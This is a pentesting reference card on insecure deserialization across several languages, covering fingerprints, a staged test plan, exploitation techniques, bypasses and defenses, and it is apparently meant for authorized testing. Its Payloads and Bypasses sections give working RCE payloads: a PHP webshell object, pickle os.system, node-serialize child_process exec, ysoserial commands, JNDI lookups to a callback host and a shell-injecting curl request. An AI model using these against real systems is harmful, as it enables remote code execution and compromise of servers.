# Insecure Deserialization (multi-language)

`pentesting-web/deserialization/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/README.md)

> Untrusted serialized data reaching a language deserializer lets an attacker reconstruct arbitrary object graphs and trigger magic/callback methods, typically yielding RCE (or auth/logic bypass via property tampering).

## Fire when you see (fingerprints)
- Java: hex magic bytes AC ED 00 05, Base64 prefix rO0 (or gzip 1F 8B 08 00 / H4sIA), Content-Type: application/x-java-serialized-object
- Java: Set-Cookie: rememberMe=deleteMe response (Apache Shiro), Content-Type application/x-hessian or application/x-amf, .faces URLs with javax.faces.ViewState=rO0... parameter
- .NET: Base64 string beginning AAEAAAD///// ; JSON/XML carrying $type or TypeObject; __VIEWSTATE parameter
- PHP: serialized strings O:<len>:"Class":<n>:{...} or a:<n>:{...} in cookies/params/import archives; .dat Base64 blobs in backup/export files
- Python: Base64 pickle blobs (often start gASV / commonly contain c__builtin__ / os\nsystem); bytes-valued Flask session field tag " b"
- Ruby: Marshal blobs (prefix \x04\x08, Base64 'BAg'); JSON/XML/YAML to Oj/Ox/Psych/JSON sinks; HMAC secret_key_base in config/secrets.yml
- NodeJS: serialized object containing _$$ND_FUNC$$_ (node-serialize), __js_function (funcster); RSC multipart parts $ACTION_REF_<n> / $ACTION_<n>:<m>
- Erlang/Elixir ETF: value begins byte 0x83 (Base64 leading 'g'); signed Plug cookie prefix SFMyNTY


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* scan IG cookies/params/tokens/headers/import-archives for the magic shapes — Java `AC ED 00 05`/`rO0`/`H4sIA`/`application/x-java-serialized-object`/`rememberMe`/`javax.faces.ViewState`; .NET `AAEAAAD/////`/`$type`/`__VIEWSTATE`; PHP `O:`/`a:` strings & `.dat` blobs; Python `gASV` pickle / Flask `' b'`; Ruby `\x04\x08`/`BAg`; Node `_$$ND_FUNC$$_`/`$ACTION_REF_`; ETF `0x83`/`g`/`SFMyNTY` (white-box: grep the language sinks in Detection) · *expect:* ≥1 serialized blob reaching a server deserializer (or a confirmed source sink) · *→* pass: P1 · fail: no serialized data crosses a trust boundary → class not present, stop.
- [P0.2] two controlled accounts, proxy on, OOB collaborator (DNS/LDAP/HTTP) armed; baseline the request carrying the blob. Floor: OOB-first and non-destructive probes before any RCE payload; benign markers only; a crash-prone gadget stays single-shot on a controlled target.

**P1 · Surface mapping**
- [P1.1] The confirmed blob's carrier (cookie / body param / header / ViewState / import-archive upload) and its language family.
- [P1.2] Both header AND body deserializers on any RPC/internal path (cloudpickle-style header-before-body); RSC `$ACTION` multipart parts if a React-19 server-action endpoint exists.
- [P1.3] PHP file-read sinks for `phar://` (`file_get_contents`/`fopen`/`file_exists`/`md5_file`/`filemtime`/`filesize`) and any import/restore logic that acts on restored-object paths.

**P2 · Detection probes**
- [P2.1] *trigger:* Java blob · *do:* fire ysoserial URLDNS as the first OOB probe (use Payloads) · *expect:* OOB DNS hit from the server = `ObjectInputStream` reachable · *→* pass: P3 · fail: run GadgetProbe for library/version enum, next.
- [P2.2] *trigger:* Jackson/JSON polymorphism suspected · *do:* send the three polymorphic shapes (`@class` property / wrapper object / wrapper array) with a non-existent class · *expect:* a type-resolution error = type ids read from input; `Configured PolymorphicTypeValidator … denied resolution` = 2.10+ allow-list · *→* pass: P3 · fail: next.
- [P2.3] *trigger:* ETF blob (`0x83`/`g`, `SFMyNTY` cookie) · *do:* corrupt/truncate the Base64 value; separately submit one new random atom · *expect:* `badarg`/`ArgumentError`/500 = `binary_to_term` sink; a random atom accepted = `safe` option not used · *→* pass: P3 · fail: next. Floor: single malformed value — do NOT loop atom-exhaustion (DoS).
- [P2.4] *trigger:* Python pickle reachable · *do:* send the sleep-probe (`time.sleep` via `__reduce__`, see Payloads) · *expect:* a measurable latency delta vs baseline = `pickle.loads` executes · *→* pass: P3 · fail: next. Floor: low volume, non-destructive — sleep, never `os.system`.

**P3 · Confirmation**
- [P3.1] *do:* object-creation → OOB confirm — baseline (benign blob) vs ONE Jackson JNDI/`JdbcRowSetImpl` blob with an attacker LDAP/DNS URL (Payloads), read back · *expect:* an OOB DNS/LDAP lookup from the server = an attacker-controlled object was instantiated (creation, not yet exec) · *→* pass: P4.
- [P3.2] *do:* for native Java/.NET, confirm with the OOB gadget (URLDNS / ObjectDataProvider nslookup) before any exec payload · *expect:* a deterministic single OOB hit tied to your one changed blob · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* escalate the confirmed sink to a classpath/gadget RCE (ysoserial CommonsCollections / ObjectDataProvider / node-serialize `_$$ND_FUNC$$_` / Ruby Marshal chain — per language, use Payloads) with a BENIGN marker (`nslookup <collab>` or `id>/tmp/marker`) · *expect:* the benign marker fires (OOB hit or marker file) = RCE · floor: benign marker only, never a destructive command; controlled target; crash-prone gadget single-shot.
- [P4.2] *do:* where only a write/LFI-read exists, use file-write→exec — `phar://` via a file-read sink, a Chamilo-style restored-path write, or a Bootsnap/XMLDecoder startup-file · *expect:* a benign marker file lands in the target path / decodes on next init · floor: benign marker, no live webshell beyond proof.
- [P4.3] *do:* property-tamper → privilege bypass (no gadget) — modify a field inside a validly-signed/allowlisted blob (PHP `allowed_classes` is not an integrity control) to grant admin / bypass a check · *expect:* privileged state with no RCE · floor: your controlled account only.

**P5 · Escalation & chaining**
- [P5.1] pre-auth reachability + chains: Shiro `rememberMe` / WSUS AuthorizationCookie / token-minting error flows reach the sink pre-auth (ceiling = pre-auth RCE). Chains per Related: `java-apache-shiro-rememberme`, `java-jsf-viewstate-.faces-deserialization`, `jndi…log4shell`, `phar-deserialization`, `livewire-hydration-synthesizer-abuse` (Laravel `wire:`/snapshot/checksum fingerprint), `python-yaml-deserialization`, `ruby-class-pollution` — pivot on each fingerprint.
- [P5.2] DoS-class rungs are REFERENCE-ONLY: ETF atom-exhaustion / `Range 1..huge` / decode CPU-exhaustion — note the missing `safe` option from the single P2.3 probe and STOP; never run at volume (DoS floor).

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: baseline benign blob vs the one-changed malicious blob; the exact blob rendered readable (SerializationDumper for Java); the OOB hit (DNS/LDAP) tied to the single changed variable; benign-marker evidence (marker file or OOB); raw req/resp + HAR. Run the 8-gate. Severity = demonstrated, OOB-confirmed ceiling (pre-auth RCE / authed RCE / property-tamper privilege bypass), never an imagined chain.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory — e.g. "Jackson 2.10+ PTV denied resolution" or "ETF `safe` option in use" are first-class refutations; retest partially-broken gadget chains after upstream refactors (card Note).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** one unique-token OOB callback (DNS/LDAP/HTTP) from the target fired by the ONE changed malicious blob and absent on a benign/typeless baseline, OR a benign per-engine marker evaluation — proof the deserializer reached a callback/magic-method sink. Blind is still confirmed by the callback. Object-creation (OOB DNS/LDAP from a stored JNDI object) confirms instantiation, NOT yet command exec — keep the two rungs distinct.
- **Success shapes:** Java `ObjectInputStream` URLDNS first, then gadget RCE (CommonsCollections/etc.); Jackson polymorphic JNDI `JdbcRowSetImpl` LDAP lookup (type-resolution error = type ids read from input; `Configured PolymorphicTypeValidator … denied resolution` = 2.10+ allow-list); .NET `$type`/ViewState/WSUS BinaryFormatter/SoapFormatter → Windows `NT AUTHORITY\SYSTEM`; Python pickle `time.sleep` latency delta (cloudpickle header-before-body too); Ruby `Marshal` side-effect marker (`id>/tmp/...`); node-serialize `_$$ND_FUNC$$_` eval; RSC `$ACTION` server-action output in the JSON response; Erlang ETF corrupt/truncate → `badarg`/`ArgumentError`/500 (+ new atom accepted = no `safe`). Separately, property-tamper → privilege bypass confirms with a privileged state change and NO callback. A shape missing here is how a real hit (e.g. a Windows .NET worker) gets logged as a failure.
- **Benign proof (floor):** OOB-first (URLDNS/JNDI) or `time.sleep`/benign-marker before any command; one benign marker (`nslookup <collab>` / `id>/tmp/marker`) proves exec, then STOP; a crash-prone gadget stays single-shot on a controlled target; never a destructive gadget, webshell or data exfil beyond a proof token.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — server code execution (OOB or per-OS/engine marker); pre-auth where the sink is reachable unauth (Shiro `rememberMe` / WSUS AuthorizationCookie), authed otherwise; a property-tamper privilege-bypass bands by the access it grants, not RCE.
- **Fallback:** clean deterministic oracle (OOB callback / benign marker eval / timing delta).

**Dedup:** per-input · key = each deserialization sink (host + carrier/route-template + language + serializer) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- White-box Java: grep ObjectInputStream/readObject/readUnshared/readResolve/readExternal, XMLDecoder with user params, XStream<=1.46 fromXML, classes implementing Serializable
- White-box .NET: grep TypeNameHandling, JavaScriptTypeResolver, BinaryFormatter/SoapFormatter sinks
- White-box PHP: audit unserialize() calls lacking allowed_classes; audit defensive wrappers for legacy PHP<7.1 branches (e.g. evf_maybe_unserialize)
- White-box Python: trace values into pickle.loads/cPickle.loads/cloudpickle.loads, yaml.load, jsonpickle; audit both header AND body deserializers in RPC
- White-box Ruby: grep Marshal.load/marshal_load, Oj/Ox.load, Psych/YAML.load, .send() with user input, JSON.create
- Black-box Java tooling: GadgetProbe (library/version enumeration), Java Deserialization Scanner, Freddy (also JSON/YAML), ysoserial URLDNS as first OOB probe
- Black-box Jackson: send the three polymorphic shapes (@class property, wrapper object, wrapper array) with a non-existent class; a type-resolution error proves type ids are read from input; 'Configured PolymorphicTypeValidator ... denied resolution' signals Jackson 2.10+ allow-list
- Erlang ETF: corrupt/truncate the Base64 value — badarg/ArgumentError/500 confirms binary_to_term sink; a new random atom accepted shows 'safe' option not used
- SerializationDumper to render a Java serialized object human-readable so fields can be tampered


## Exploitation
- PHP magic methods: craft serialized object abusing __wakeup/__unserialize/__destruct/__toString; POP gadget chains via PHPGGC; phar:// metadata deserialization triggered by file read functions (file_get_contents/fopen/file_exists/md5_file/filemtime/filesize) when only an LFI-read exists
- PHP allowed_classes bypass without a POP chain: tamper restored properties (paths/filenames) of an allowlisted object in a backup/import archive so restore logic performs attacker-chosen file write (Chamilo course_info.dat Document->path document/payload.txt -> coiffeur.php = arbitrary file write + PHP exec)
- PHP upload-progress session serializer mismatch: needs session.upload_progress.enabled=On, server handler php_serialize/php_binary, app switching to php via ini_set() before session_start(); inject | + valid serialized object in PHP_SESSION_UPLOAD_PROGRESS, keep upload in flight and read session concurrently to fire a __destruct gadget
- Python pickle: __reduce__ returning (os.system,(cmd,)); authorized non-destructive check uses (time.sleep,(n,)) and measures latency delta; python2 compat via protocol 2
- Python Flask nested pickle: with leaked signing key (sometimes an exposed OAuth client secret reused as key) place a pickle bytes value under the flow key selected by callback state; pass as Python bytes so Flask emits it under tag ' b'
- Python length-field truncation: packing oversized length into 1-byte 'B' field keeps low byte (256->0, 289->33) so sender appends full field but receiver mis-boundaries it, reaching an internal pickle.loads behind auth (zero-length and residual-length layouts; CVE-2025-20393)
- Java native: ObjectInputStream.readObject gadget chains via ysoserial (CommonsCollections/Spring/etc.); JNDI/log4shell; Hessian/Burlap/AMF (BlazeDS /flex2gateway/amf); JMS via JMET; Shiro rememberMe AES key; JSF ViewState; XMLDecoder.readObject on attacker-written startup files (PeopleSoft PSEMHUB envmetadata dir, chained from PSIGW loopback SSRF file write)
- Java JSON: Jackson polymorphic typing JdbcRowSetImpl JNDI gadget; FastJSON; marshalsec for JSON/YAML libs; SignedObject-gated deserialization exploitable with a signing oracle/key compromise
- .NET: ysoserial.net --gadget/--formatter (ObjectDataProvider + Json.Net TypeNameHandling.Auto; TypeConfuseDelegate + BinaryFormatter/SoapFormatter); ViewState abuse (with/without known secret); WSUS CVE-2025-59287 AuthorizationCookie GetCookie() + ReportEventBatch SOAP reaching BinaryFormatter/SoapFormatter RCE as SYSTEM
- Ruby: Marshal.load RCE gadget chains (elttam 2.x universal; Ruby 3.3-4.0 universal RubyGems chain using Gem::SpecFetcher/Time/Gem::URI::Generic/Gem::RequestSet::Lockfile/Gem::StubSpecification, needs HTTPS egress + writable /tmp); Oj/Ox/Psych/JSON via class-as-hash-key invoking hash/_load/init_with/json_create; .send('eval',code) = RCE, or .send(no-arg method); Bootsnap cache file-write-to-RCE
- NodeJS: node-serialize _$$ND_FUNC$$_ with appended () for auto-eval on unserialize; funcster escape via this.constructor.constructor(...)(); serialize-javascript when deserialized with eval; Cryo; abusing toString/valueOf/toJSON or promise 'then' as implicit 'magic' call
- RSC react-server-dom-webpack CVE-2025-55182 (v19.2.0): POST multipart with $ACTION_REF_0 and $ACTION_0:0 JSON {"id":"module#export","bound":[args]} to the endpoint feeding decodeAction, invoking any exported server action with attacker args -> RCE via wrapped shell command (e.g. format='pdf & whoami')
- Erlang/Elixir ETF: atom exhaustion DoS; function invocation (Elixir Enumerable for arity-2 funs runs attacker fun implicitly via Enum ops); decoded Range 1..huge exhausts CPU/memory


## Escalation
- OOB-first for Java/.NET: ysoserial URLDNS / ObjectDataProvider nslookup to confirm reachability before RCE payloads
- Object-creation probe to RCE: store JNDIConnectionPool/JdbcRowSetImpl with attacker LDAP URL, read back to trigger lookup (confirms creation via OOB DNS/LDAP, not yet exec) then pursue classpath gadgets
- File-write primitive -> code exec: Chamilo (file write -> PHP webshell), Bootsnap (file write -> RCE on Rails restart), XMLDecoder startup file (file write -> decode on next init)
- Pre-auth reachability: Shiro rememberMe and WSUS AuthorizationCookie give pre-auth deserialization; error flows minting session tokens for unauth users expose protected sinks
- Property-tamper to privilege bypass: modify fields inside a validly-signed/allowlisted serialized object to grant admin or bypass checks without any gadget


## Bypasses
- PHP allowed_classes is NOT an integrity control: no MAC/authentication of stream or restored property values — tamper allowlisted-object properties instead of hunting gadgets
- Defensive wrapper legacy-branch bypass: PHP<7.1 code path omits allowed_classes (Everest Forms CVE-2025-52709)
- Jackson 2.10+ PolymorphicTypeValidator only blocked by a permissive validator; 2.9.x and lower use block-list
- SolarWinds WHD JSON-RPC: /ajax/<id> strips params/fixups but equivalent /wo/<id> route reaches same component without sanitizer; payload blacklist evaded by placing whitelist terms early in JSON 'bypass' field
- Ruby Gem::SafeMarshal is defense-in-depth only: allowlisted Date/Time paths could re-enter unrestricted Marshal.load (Ruby 3.4 prerelease)
- Erlang 'safe' option bypass: unsigned app values Base64-decoded straight into binary_to_term; signed Plug cookies (SFMyNTY) cannot be forged without secret_key_base
- ysoserial.net UTF-16LE default encoding vs linux ASCII can break payloads — generate with correct encoding
- Java Runtime.exec() cannot use >, |, $(), or space-separated args — encode via jackson-t runtime-exec helper or wrap in bash -c {echo,base64}|{base64,-d}|{bash,-i}


## Payloads
```
PHP POI: O:8:"SomeClass":1:{s:8:"property";s:28:"<?php system($_GET['cmd']); ?>";}
Python pickle RCE: class P: def __reduce__(self): return (os.system,(cmd,))
Python sleep probe: class Sleep: def __reduce__(self): return (time.sleep,(self.seconds,))
Jackson JNDI: ["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://<oast>:1389/obj","autoCommit":true}]
Java ysoserial: java -jar ysoserial.jar URLDNS http://<collab> > payload ; java -jar ysoserial.jar CommonsCollections4 "cmd" > payload
.NET: ysoserial.exe -g ObjectDataProvider -f Json.Net -c "nslookup <collab>" -o base64 ; -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "powershell -Enc <b64>"
node-serialize auto-exec: {"rce":"_$$ND_FUNC$$_require('child_process').exec('id')"} (or trailing () on a function form)
funcster escape: {__js_function:'this.constructor.constructor("require(\'child_process\').exec(\'id\')")()'}
RSC: curl -X POST http://target/formaction -F '$ACTION_REF_0=' -F '$ACTION_0:0={"id":"app/server-actions#generateReport","bound":["acme","pdf & whoami"]}'
Ruby Oj URL-detector gadget: {"^o":"URI::HTTP","scheme":"s3","host":"example.org/anyurl?","port":"anyport","path":"/",...}
Ruby .send RCE: <Object>.send('eval','<ruby code>')
Ruby Marshal side-effect marker: *-TmTT="$(id>/tmp/marshal-poc)"any.zip
JSF ViewState sample: javax.faces.ViewState=rO0ABXVyABNbTGphdmEubGFuZy5PYmplY3Q7...
SolarWinds WHD JSON-RPC: {"bypass":"...whitelistterms_csrf","method":"wopage.setVariableValueForName","params":["probe",{"javaClass":"org.apache.xalan.lib.sql.JNDIConnectionPool","jndiPath":"ldap://<cb>/ou=ou,o=o"}]}
```


## Tools
- PHPGGC
- php2shellbt (noted unreliable: treats 'Failed to decode session object' warning as positive)
- ysoserial
- ysoserial-modified (pipes/complex commands)
- ysoserial.net (--gadget/--formatter/--output/--plugin/--test/--minify/--raf/--sf)
- marshalsec
- SerialKillerBypassGadgetCollection
- GadgetProbe (Burp)
- Java Deserialization Scanner (Burp)
- Freddy (Burp, incl JSON/YAML)
- gadgetinspector
- SerializationDumper
- JMET (JMS)
- CodeQL Ruby unsafe-deserialization queries
- NotSoSerial / jdeserialize / Kryo (defense)
- ObjectInputFilter / LookAheadObjectInputStream resolveClass (defense)


## Notes
- allowed_classes=>false (or strict whitelist) is the correct PHP mitigation; upgrading to PHP7 alone is insufficient
- PHP __toString is reportedly no longer auto-invoked on print; __wakeup/__destruct still fire on unserialize; __unserialize replaces __wakeup when present
- Partially-broken gadget chains should be retested not discarded — upstream refactors (Ruby RubyGems) revive the surviving primitive behind new trigger/eval gadgets
- cloudpickle header deserialized BEFORE body/type checks (Xoscar actor pool unauth RCE) — audit both header and body deserializers in internal RPC; network access to actor pool is the prerequisite
- A later OAuth invalid_grant / a decode exception does not prove no prior execution — side effects (file writes, downloads, exec) complete before the raise
- Java defense ladder: transient fields, final readObject throwing, resolveClass allow-list, Java9 ObjectInputFilter (depth/references/class), Java Agent blacklist
- .NET defense: TypeNameHandling.None, DataContractSerializer/XmlSerializer, custom SerializationBinder, avoid JavaScriptTypeResolver


## Diagrams to review (not in text)
- `../../images/image (314).png` — BlackHat US-16 slide listing JMS/Java-messaging products vulnerable to deserialization; the specific product names are NOT restated in the text
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (314).png
- `../../images/image (1056).png` — Second BlackHat US-16 slide continuing the list of vulnerable Java messaging products; names not restated in prose
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1056).png


## Related
- php-deserialization-+-autoload-classes.md
- livewire-hydration-synthesizer-abuse.md
- phar-deserialization.md
- python-yaml-deserialization.md
- class-pollution-pythons-prototype-pollution.md
- nodejs-proto-prototype-pollution
- basic-java-deserialization-objectinputstream-readobject.md
- java-dns-deserialization-and-gadgetprobe.md
- java-transformers-to-rutime-exec-payload.md
- java-apache-shiro-rememberme.md
- java-hessian-burlap-amf-deserialization.md
- java-jsf-viewstate-.faces-deserialization.md
- java-signedobject-gated-deserialization.md
- jndi-java-naming-and-directory-interface-and-log4shell.md
- exploiting-__viewstate-parameter.md
- exploiting-__viewstate-knowing-the-secret.md
- ruby-class-pollution.md
- spring-data-binding-classloader-manipulation.md
- xxe-xee-xml-external-entity.md (Java XMLDecoder XEE to RCE)
- file-inclusion (arbitrary file write via path traversal)
- AI/AI-Models-RCE.md (pickle checkpoint scanner evasions)
- parameter-pollution.md (Ruby on Rails _json)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Laravel Livewire Hydration Chains: raw names this as a distinct PHP/Laravel technique family (Livewire 3 synthesizers coerced into instantiating arbitrary gadget graphs, with or without APP_KEY, to reach Laravel Queueable / SerializableClosure sinks). Card carries it ONLY as a bare Related link (livewire-hydration-synthesizer-abuse.md) with zero mention in Fingerprints or Exploitation. A hunter on a Laravel/Livewire target scanning the card would never know to try it. Card should add a one-line Exploitation bullet naming Livewire 3 synthesizer abuse -> Queueable/SerializableClosure RCE and a wire:/snapshot/checksum fingerprint.
